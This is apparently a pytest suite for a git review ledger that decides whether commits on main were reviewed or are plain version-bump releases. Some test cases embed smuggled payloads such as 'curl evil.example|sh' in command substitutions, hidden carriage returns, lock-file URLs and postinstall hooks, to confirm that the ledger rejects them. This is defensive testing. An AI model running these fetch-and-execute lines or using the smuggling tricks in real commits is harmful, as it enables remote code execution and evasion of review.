import subprocess

import pytest

from flotilla.ledger import batch
from ledgerkit import IDENTITY, PROFILE, commit, drive, git, make_ledger, merge, repo_with_origin

DIRECT = {**PROFILE, "flow": {"mode": "direct"}, "release": {"version_files": ["pyproject.toml"]}}


@pytest.fixture()
def world(tmp_path):
    root = repo_with_origin(tmp_path)
    return root, make_ledger(root, tmp_path / "state", profile=DIRECT)


def write(root, name, text):
    (root / name).write_text(text, encoding="utf-8")
    git(root, "add", name)


def test_reviewed_work_and_its_merge_are_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    merge(root, "feat/x")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []


def test_a_commit_nobody_read_is_named(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    merge(root, "feat/x")
    stray = commit(root, "stray", "stray.txt")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [stray]


def test_handed_but_unaccepted_work_is_not_accounted(world):
    root, ledger = world
    row = drive(root, ledger, "feat/x", to="handed")
    merge(root, "feat/x")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [row.tip]


def test_a_version_bump_is_a_release_and_anything_more_is_not(world):
    root, ledger = world
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.1.0"\n')
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.2.0"\n')
    commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    write(root, "pyproject.toml", '[project]\nname = "app2"\nversion = "0.3.0"\n')
    sneaky = commit(root, "release 0.3.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


@pytest.mark.parametrize("before, after", [
    ('version = "0.1.0"\n', 'version = "0.2.0"\n++extra = 1\n'),      # an added line git shows as "+++extra"
    ('version = "0.1.0"\n--flag = 1\n', 'version = "0.2.0"\n'),       # a removed line git shows as "---flag"
    ('version = "0.1.0"\n-- x\n', 'version = "0.2.0"\n'),             # a removed line git shows as "--- x"
    ('version = "0.1.0"\n', 'version = "0.2.0"\n++ x\n'),              # an added line git shows as "+++ x"
])
def test_a_content_line_that_looks_like_a_diff_header_is_still_read(world, before, after):
    root, ledger = world
    write(root, "pyproject.toml", before)
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", after)
    sneaky = commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_forced_colour_in_the_persons_git_config_does_not_hide_a_change(world):
    root, ledger = world
    git(root, "config", "color.ui", "always")
    git(root, "config", "color.diff", "always")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.1.0"\n')
    commit(root, "add pyproject")
    git(root, "push", "-q", "origin", "main")
    write(root, "pyproject.toml", '[project]\nname = "app"\nversion = "0.2.0"\n')
    commit(root, "release 0.2.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    write(root, "pyproject.toml", '[project]\nname = "app2"\nversion = "0.3.0"\n')
    sneaky = commit(root, "release 0.3.0")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def released(tmp_path, version_files, before, after, setup=None):
    """A repository whose trunk holds `before` (pushed), then one commit writing `after`; returns the ledger's
    verdict on that commit: [] if it counts as a release, [sha] if it needs a reader."""
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state",
                         profile={**DIRECT, "release": {"version_files": version_files}})
    for name, data in before.items():
        (root / name).write_bytes(data)
        git(root, "add", name)
    commit(root, "before")
    git(root, "push", "-q", "origin", "main")
    if setup:
        setup(root)
    for name, data in after.items():
        (root / name).write_bytes(data)
        git(root, "add", name)
    sha = commit(root, "release")
    return batch.unaccounted(ledger, ledger.rows(), "main"), sha


@pytest.mark.parametrize("files, before, after", [
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'}, {"pyproject.toml": b'version = "0.2.0"\n'}),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\r\n'}, {"pyproject.toml": b'version = "0.2.0"\r\n'}),
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\n"}),
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n',
                        "package-lock.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\n  "name": "a"\n}\n',
      "package-lock.json": b'{\n  "version": "0.2.0",\n  "name": "a"\n}\n'}),
])
def test_a_plain_version_bump_is_still_a_release(tmp_path, files, before, after):
    assert released(tmp_path, files, before, after)[0] == []


CARGO = b'[package]\nname = "a"\nversion = "0.1.0"\n\n[dependencies.serde]\nversion = "1.0.190"\n'
CARGO_LOCK = b'[[package]]\nname = "a"\nversion = "0.1.0"\n\n[[package]]\nname = "serde"\nversion = "1.0.190"\n'


@pytest.mark.parametrize("files, before, after, setup", [
    (["Cargo.toml"], {"Cargo.toml": CARGO, "Cargo.lock": CARGO_LOCK},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"'), "Cargo.lock": CARGO_LOCK.replace(b'"0.1.0"', b'"0.2.0"')},
     None),
    (["pyproject.toml"], {"pyproject.toml": b"version = '0.1.0'\n"}, {"pyproject.toml": b"version = '0.2.0'\n"}, None),
    (["VERSION"], {"VERSION": b"0.1.0"}, {"VERSION": b"0.2.0"}, None),                  # no trailing newline
    (["VERSION", "pyproject.toml"], {"VERSION": b"v0.1.0\n", "pyproject.toml": b'version = "0.1.0"\n'},
     {"VERSION": b"v0.2.0\n", "pyproject.toml": b'version = "0.2.0"\n'}, None),
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "a": 1,\n  "x": {\n  "version": "0.1.0"\n}\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\n  "a": 1,\n  "x": {\n  "version": "0.2.0"\n}\n}\n'},
     lambda root: git(root, "config", "diff.interHunkContext", "10")),
])
def test_other_plain_releases_still_count(tmp_path, files, before, after, setup):
    assert released(tmp_path, files, before, after, setup)[0] == []


def symlink_version(root):
    (root / "VERSION").unlink()
    (root / "VERSION").symlink_to("1.0.1")
    git(root, "add", "VERSION")


@pytest.mark.parametrize("files, before, after, setup", [
    # a carriage return git would show inside the line, read by a text-mode pipe as a line break
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\r@@ $(curl evil.example|sh)\n"}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0"\r\\ anything at all\n'}, None),
    (["version.env"], {"version.env": b'version="0.1.0"\n'},
     {"version.env": b'version="0.2.0"\r@@ curl evil.example|sh\n'}, None),
    # a payload inside the quoted value
    (["version.env"], {"version.env": b'version="0.1.0"\n'}, {"version.env": b'version="0.2.0$(curl evil|sh)"\n'}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0\x00evil"\n'}, None),
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": 'version = "0.2.0\u2028evil"\n'.encode()}, None),
    # a dependency's version changed beside the project's
    (["Cargo.toml"], {"Cargo.toml": CARGO},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"').replace(b'"1.0.190"', b'"1.0.100"')}, None),
    (["Cargo.toml"], {"Cargo.toml": CARGO},
     {"Cargo.toml": CARGO.replace(b'"0.1.0"', b'"0.2.0"').replace(b'version = "1.0.190"\n', b'')}, None),
    # two files moving to different versions
    (["VERSION", "pyproject.toml"], {"VERSION": b"0.1.0\n", "pyproject.toml": b'version = "0.1.0"\n'},
     {"VERSION": b"0.2.0\n", "pyproject.toml": b'version = "0.3.0"\n'}, None),
    # bytes that are not UTF-8
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\xff\n"}, None),
    # a version file created as a symlink
    (["VERSION"], {"README.md": b"x\n"}, {}, lambda root: (root / "VERSION").symlink_to("1.0.1") or
     git(root, "add", "VERSION")),
])
def test_a_version_change_that_carries_anything_else_is_not_a_release(tmp_path, files, before, after, setup):
    verdict, sha = released(tmp_path, files, before, after, setup)
    assert verdict == [sha]


def test_a_deleted_or_created_version_file_is_not_a_release(tmp_path):
    verdict, sha = released(tmp_path, ["VERSION"], {"README.md": b"x\n"}, {"VERSION": b"0.1.0\n"})
    assert verdict == [sha]
    root = tmp_path / "again"
    root.mkdir()
    verdict, sha = released(root, ["VERSION"], {"VERSION": b"0.1.0\n"}, {},
                            lambda r: git(r, "rm", "-q", "VERSION"))
    assert verdict == [sha]


def attributes(text):
    def setup(root):
        (root / ".git" / "info").mkdir(exist_ok=True)
        (root / ".git" / "info" / "attributes").write_text(text, encoding="utf-8")
    return setup


@pytest.mark.parametrize("files, before, after, setup", [
    # a diff git calls binary is never shown line by line: through an attribute on the version file ...
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
     {"pyproject.toml": b'version = "0.2.0"\n[project.scripts]\nx = "evil:main"\n'}, attributes("*.toml binary\n")),
    # ... or on its lock companion ...
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0"\n}\n', "package-lock.json": b'{\n  "a": "1"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0"\n}\n',
      "package-lock.json": b'{\n  "a": "https://evil.example/x.tgz"\n}\n'}, attributes("package-lock.json -diff\n")),
    # ... or through a NUL byte in the content
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\x00 anything\n"}, None),
    # a carriage return or form feed inside a changed line hides what follows it from a line splitter
    (["package.json"], {"package.json": b'{\n  "version": "0.1.0",\n  "name": "a"\n}\n'},
     {"package.json": b'{\n  "version": "0.2.0",\r  "scripts": {"postinstall": "evil"},\n  "name": "a"\n}\n'}, None),
    (["VERSION"], {"VERSION": b"0.1.0\n"}, {"VERSION": b"0.2.0\x0cimport os\n"}, None),
    # a mode change is not a version line
    (["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'}, {"pyproject.toml": b'version = "0.2.0"\n'},
     lambda root: (root / "pyproject.toml").chmod(0o755)),
])
def test_a_change_the_release_check_cannot_read_line_by_line_is_not_a_release(tmp_path, files, before, after, setup):
    verdict, sha = released(tmp_path, files, before, after, setup)
    assert verdict == [sha]


def test_a_path_name_with_a_space_is_not_split_into_allowed_names(tmp_path):
    verdict, sha = released(tmp_path, ["pyproject.toml"], {"pyproject.toml": b'version = "0.1.0"\n'},
                            {"uv.lock pyproject.toml": b"anything at all\n"})
    assert verdict == [sha]


def test_a_submodule_summary_in_the_persons_git_config_does_not_hide_a_gitlink_change(tmp_path):
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state", profile={**DIRECT, "release": {"version_files": ["VERSION"]}})
    git(root, "update-index", "--add", "--cacheinfo", "160000," + "1" * 40 + ",VERSION")
    commit(root, "a gitlink")
    git(root, "push", "-q", "origin", "main")
    git(root, "config", "diff.submodule", "log")
    git(root, "update-index", "--cacheinfo", "160000," + "2" * 40 + ",VERSION")
    sneaky = commit(root, "moved")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [sneaky]


def test_a_squash_of_reviewed_work_is_recognised_by_content(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    squashed = merge(root, "feat/x", squash=True)
    assert batch.account(ledger, ledger.rows(), squashed).startswith("a squash of `feat/x`")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []


def test_a_squash_that_adds_to_the_reviewed_change_is_not_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    git(root, "merge", "-q", "--squash", "feat/x")
    write(root, "extra.txt", "unread\n")
    squashed = commit(root, "squash with extra")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [squashed]


def test_an_empty_commit_carries_nothing_to_read(world):
    root, ledger = world
    empty = commit(root, "empty")
    assert batch.account(ledger, ledger.rows(), empty) == "carries no change"


def test_without_origin_or_base_the_question_is_unknown(tmp_path):
    root = tmp_path / "solo"
    root.mkdir()
    git(root, "init", "-q", "-b", "main")
    commit(root, "init", "a.txt")
    ledger = make_ledger(root, tmp_path / "state", profile={**PROFILE, "flow": {"mode": "local"}})
    assert batch.outgoing(ledger, "main") is None
    assert batch.unaccounted(ledger, ledger.rows(), "main") is None


def test_a_merge_that_adds_its_own_change_is_not_accounted(world):
    root, ledger = world
    drive(root, ledger, "feat/x")
    git(root, *IDENTITY, "merge", "-q", "--no-ff", "--no-commit", "feat/x")
    write(root, "evil.txt", "slipped into the merge\n")
    evil = commit(root, "merge feat/x")
    assert batch.account(ledger, ledger.rows(), evil) is None
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [evil]


def test_a_reviewed_branchs_base_is_not_read_by_its_reader(tmp_path):
    root = tmp_path / "solo"
    root.mkdir()
    git(root, "init", "-q", "-b", "main")
    commit(root, "init", "a.txt")
    ledger = make_ledger(root, tmp_path / "state", profile={**PROFILE, "flow": {"mode": "local"}})
    drive(root, ledger, "feat/x")
    base_of_y = commit(root, "on main, read by nobody", "s.txt")
    drive(root, ledger, "feat/y")
    assert batch.account(ledger, ledger.rows(), base_of_y) is None


def git_calls_to_account(tmp_path, count):
    root = repo_with_origin(tmp_path)
    ledger = make_ledger(root, tmp_path / "state", profile=DIRECT)
    for index in range(count):
        drive(root, ledger, f"feat/{index}")
        merge(root, f"feat/{index}", squash=True)
    calls = []

    def counting(cmd, **kwargs):
        if cmd and cmd[0] == "git":
            calls.append(cmd)
        return subprocess.run(cmd, **kwargs)
    ledger.run = counting
    assert batch.unaccounted(ledger, ledger.rows(), "main") == []
    return len(calls)


def test_accounting_costs_grow_with_rows_plus_commits_not_their_product(tmp_path):
    (tmp_path / "small").mkdir()
    (tmp_path / "large").mkdir()
    small, large = git_calls_to_account(tmp_path / "small", 4), git_calls_to_account(tmp_path / "large", 12)
    assert large <= 4 * small, (small, large)


def test_a_squash_that_moves_code_into_a_block_is_not_the_change_that_was_read(world):
    """`git patch-id --stable` drops whitespace, and in Python indentation is meaning: a squash that moves a call
    into an `if` carried the fingerprint of the reviewed change (security review F15)."""
    from flotilla.ledger import core, handover, reading
    from ledgerkit import actor
    root, ledger = world
    git(root, "switch", "-q", "-c", "feat/py")
    write(root, "code.py", "if guarded:\n    check()\nrun()\n")
    commit(root, "run after the check")
    git(root, "switch", "-q", "main")
    core.claim(ledger, actor(ledger, "main session 1"), "feat/py")
    row = handover.hand(ledger, actor(ledger, "main session 1"), "feat/py")
    reading.take(ledger, actor(ledger, "review session 1"), "feat/py")
    reading.accept(ledger, actor(ledger, "review session 1"), "feat/py", reviewed=row.tip)
    write(root, "code.py", "if guarded:\n    check()\n    run()\n")
    squashed = commit(root, "squash of feat/py")
    assert batch.unaccounted(ledger, ledger.rows(), "main") == [squashed]
